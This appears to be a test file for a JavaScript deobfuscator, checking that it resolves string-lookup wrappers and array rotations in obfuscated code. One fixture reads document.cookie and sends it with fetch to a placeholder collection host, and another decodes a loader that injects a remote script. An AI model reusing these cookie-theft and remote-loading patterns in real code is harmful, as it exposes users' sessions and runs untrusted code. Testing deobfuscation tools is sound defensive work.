import test from 'node:test';
import assert from 'node:assert/strict';
import { deobfuscate } from '../src/index.js';
import { wrappedLoader } from './helpers/obfuscated.js';
import { parse } from 'acorn';

const lookup = `
  var words = ['length', 'push', 'shift', 'https://collect.example/'];
  function read(i) { i = i - 0x10; var value = words[i]; return value; }
  function wrapper(a, b) { return read(b - 0x20); }
  function outer(a, b) { return wrapper(b, a + 0x10); }
`;

test('preserves a queue length when its mutators have computed names', () => {
  const { code } = deobfuscate(`${lookup}
    var queue = [];
    function capture(value) { queue[read(0x11)](value); }
    function send() {
      if (!queue[read(0x10)]) return;
      fetch(read(0x13), {body: queue[read(0x12)]()});
    }
    capture(document.cookie); send();
  `);
  assert.match(code, /queue\.length/);
  assert.doesNotMatch(code, /if\s*\(true\)/);
  assert.match(code, /queue\.push\(value\)/);
  assert.match(code, /queue\.shift\(\)/);
});

test('does not trust a lookup table mutated through a computed method', () => {
  const { code } = deobfuscate(`${lookup} words[read(0x12)](); fetch(read(0x13));`);
  assert.match(code, /fetch\(read\(0x13\)\)/);
  assert.match(code, /function read\b/);
});

test('removes resolved lookup wrapper chains from readable output', () => {
  const { code } = deobfuscate(`${lookup} fetch(outer(0x23, 0));`);
  assert.match(code, /fetch\("https:\/\/collect\.example\/"\)/);
  assert.doesNotMatch(code, /function (?:read|wrapper|outer)\b/);
});

test('keeps lookup wrapper chains needed by unresolved calls and aliases', () => {
  const { code } = deobfuscate(`${lookup}
    var alias = outer;
    fetch(alias(0x23, 0));
    window.lookup = alias;
    console.log(outer(dynamicIndex, 0));
  `);
  assert.match(code, /fetch\("https:\/\/collect\.example\/"\)/);
  assert.match(code, /function read\b/);
  assert.match(code, /function wrapper\b/);
  assert.match(code, /function outer\b/);
  assert.match(code, /var alias = outer/);
});

test('removes solved rotations containing lookup wrapper declarations', () => {
  const { code } = deobfuscate(wrappedLoader());
  assert.match(code, /createElement\("script"\)/);
  assert.match(code, /https:\/\/cdn\.collect-tasks\.example\.net\/ld/);
  assert.doesNotMatch(code, /parseInt|charCodeAt|function _0x[\da-f]+\([^)]*,/);
});

test('removes a leading rotation while preserving parentheses around the payload', () => {
  const setup = `
    function table() { var a = ['2', '1', 'https://collect.example/']; table = function(){return a;}; return table(); }
    function read(i) { i = i - 0x10; var a = table(); var value = a[i]; return value; }
  `;
  const rotation = `function(get, goal) {
    function wrap(i) { return read(i + 0x10); }
    var a = get();
    while (true) { try {
      var sum = parseInt(wrap(0)) + parseInt(wrap(1));
      if (sum === goal) break; else a.push(a.shift());
    } catch (error) { a.push(a.shift()); } }
  }(table, 3)`;
  for (const payload of ['fetch(read(0x12))', '"use strict"']) {
    const { code } = deobfuscate(`${setup} (${rotation}, ((${payload})));`);
    const ast = parse(code, {ecmaVersion: 'latest', sourceType: 'script'});
    assert.ok(ast.body.every(statement => !statement.directive));
    assert.doesNotMatch(code, /parseInt|function (?:table|read|wrap)\b/);
    assert.match(code, payload.startsWith('fetch') ? /fetch\("https:\/\/collect\.example\/"\)/ : /"use strict"/);
  }
});
